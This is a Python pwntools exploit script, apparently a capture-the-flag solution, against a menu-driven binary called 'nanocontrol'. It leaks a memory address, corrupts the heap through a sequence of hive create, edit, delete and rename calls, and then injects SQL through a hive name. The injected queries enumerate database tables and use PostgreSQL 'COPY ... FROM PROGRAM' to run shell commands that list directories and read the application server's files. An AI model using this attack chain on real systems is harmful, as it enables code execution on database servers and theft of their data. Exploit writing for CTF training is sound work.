#!/usr/bin/python3
from functools import wraps
from contextlib import contextmanager

from pwn import *

context(log_level="INFO")
context.terminal = ["tmux", "split-window", "-h"]

GDB_HOST, GDB_PORT = "127.0.0.1", 31337
REMOTE_HOST, REMOTE_PORT = "127.0.0.1", 8082
exe = ELF("./nanocontrol")


def br(func, off=0):
    return f"b *{func}+{off}"


def gdb_script(*args):
    return "\n".join(args) + "\n"


gdbscript = gdb_script(
    br("main"),
    "continue",
    br("debug"),
)


@contextmanager
def launch(local=True, debug=False, aslr=False, argv=None, envp=None):
    global target
    target = None

    try:
        if local:
            global exe

            context.binary = exe

            if debug:
                target = remote(REMOTE_HOST, REMOTE_PORT)
                # gdb.attach((GDB_HOST, GDB_PORT), exe=exe.path, gdbscript=gdbscript)
            else:
                target = process([exe.path] + (argv or []), env=envp, aslr=aslr)
        # else:
        yield target
    finally:
        if target:
            target.close()


def main():
    try:
        attack()
    except Exception as e:
        log.exception(f"An error occurred in main: " + str(e))


def create_hive(idx, hive_name):
    target.sendlineafter(b"Enter command: ", b"1")
    target.sendlineafter(b"Enter hive index: ", str(idx).encode())
    target.sendlineafter(b"Enter hive name size (0-64): ", str(len(hive_name)).encode())
    target.sendlineafter(b"Enter hive name: ", hive_name.encode())
    target.sendlineafter(b"Enter hive population (0-1000): ", str(500).encode())


def edit_hive(idx, hive_name, size=0):
    target.sendlineafter(b"Enter command: ", b"3")
    target.sendlineafter(b"Enter hive index to edit: ", str(idx).encode())
    if size == 0:
        target.sendlineafter(
            b"Enter new hive name size (0-128): ", str(len(hive_name)).encode()
        )
    else:
        target.sendlineafter(b"Enter new hive name size (0-128): ", str(size).encode())
    target.sendlineafter(b"Enter new hive name: ", hive_name.encode())
    target.sendlineafter(b"Enter new hive population (0-1000): ", str(500).encode())


def rename_hive(idx, hive_name):
    target.sendlineafter(b"Enter command: ", b"4")
    target.sendlineafter(b"Enter hive index to rename: ", str(idx).encode())
    target.sendlineafter(
        b"Enter new hive name",
        hive_name if isinstance(hive_name, bytes) else hive_name.encode(),
    )


def delete_hive(idx):
    target.sendlineafter(b"Enter command: ", b"2")
    target.sendlineafter(b"Enter hive index to delete: ", str(idx).encode())


def display_hive(idx):
    target.sendlineafter(b"Enter command: ", b"5")
    target.sendlineafter(b"Enter hive index to display: ", str(idx).encode())
    return target.recvuntil(b"Commands:")


def push():
    target.sendlineafter(b"Enter command: ", b"6")
    return target.recvuntil(b"Commands:").decode()


def show():
    target.sendlineafter(b"Enter command: ", b"0")
    return target.recvuntil(b"Commands:").decode()


def ensure(func):
    @wraps(func)
    def wrapper(*args, **kwargs):
        while not func(*args, **kwargs):
            log.warning(f"Retrying {func.__name__} due to failure...")

    return wrapper


@ensure
def sqli(sql, prepend=True):
    try:
        with launch(debug=True):
            if prepend:
                sql = "INSERT INTO hives " + sql
            if len(sql) > 94:
                log.error(f"SQL query [{sql}] is too long for the hive name field.")
                return
            target.sendlineafter(
                b"Enter application credentials: ",
                b"DCI{1-5ab6aaa2-23dd-4f46-a243-1d3914ff26b5}",
            )
            target.sendlineafter(b"[Y/n]", b"n")

            rcvd = display_hive(10)
            rcvd = rcvd.split(b"Hive '")[1].split(b"' has population")[0]
            leak = int.from_bytes(rcvd, "little")
            log.info(f"Session ID addr: {hex(leak)}")

            create_hive(0, "A" * 64)
            create_hive(1, "A" * 64)
            edit_hive(0, "B" * 100)
            edit_hive(1, "B" * 100)

            create_hive(2, "A" * 64)
            edit_hive(2, "B" * 100)

            delete_hive(0)

            edit_hive(1, "A" * 100)

            delete_hive(2)
            delete_hive(0)

            rename_hive(1, p64(leak))

            create_hive(2, "A" * 64)
            edit_hive(2, "A" * 100)
            edit_hive(2, "A" * 100)
            rename_hive(2, f"');{sql} --")

            print(push())
            print(show())
    except EOFError as e:
        log.warning(f"An error occurred in sqli")
        return False
    return True


def leak_tables():
    # max len: 76 if prepend is true
    #         94 otherwise
    sqli(
        "CREATE VIEW c AS SELECT * FROM information_schema.columns WHERE table_name='users'",
        False,
    )
    sqli(
        "CREATE VIEW d AS SELECT * FROM information_schema.columns WHERE table_name='settings'",
        False,
    )
    sqli("SELECT nextval('hives_id_seq'),column_name,0 FROM c")
    sqli("SELECT nextval('hives_id_seq'),column_name,0 FROM d")
    sqli("SELECT nextval('hives_id_seq'),setting_key,0 FROM settings")
    sqli("SELECT nextval('hives_id_seq'),setting_value,0 FROM settings")
    sqli("COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la .'", False)
    sqli("COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la ../../../../../../../app'", False)
    sqli("COPY new_hive_requests (session_id) FROM PROGRAM 'cat /app/.application_server.*'", False)
    sqli("SELECT nextval('hives_id_seq'),session_id,0 FROM new_hive_requests")


def attack():
    leak_tables()
    # sqli("SELECT tayeule, 0 FROM dddccciii")


if __name__ == "__main__":
    main()
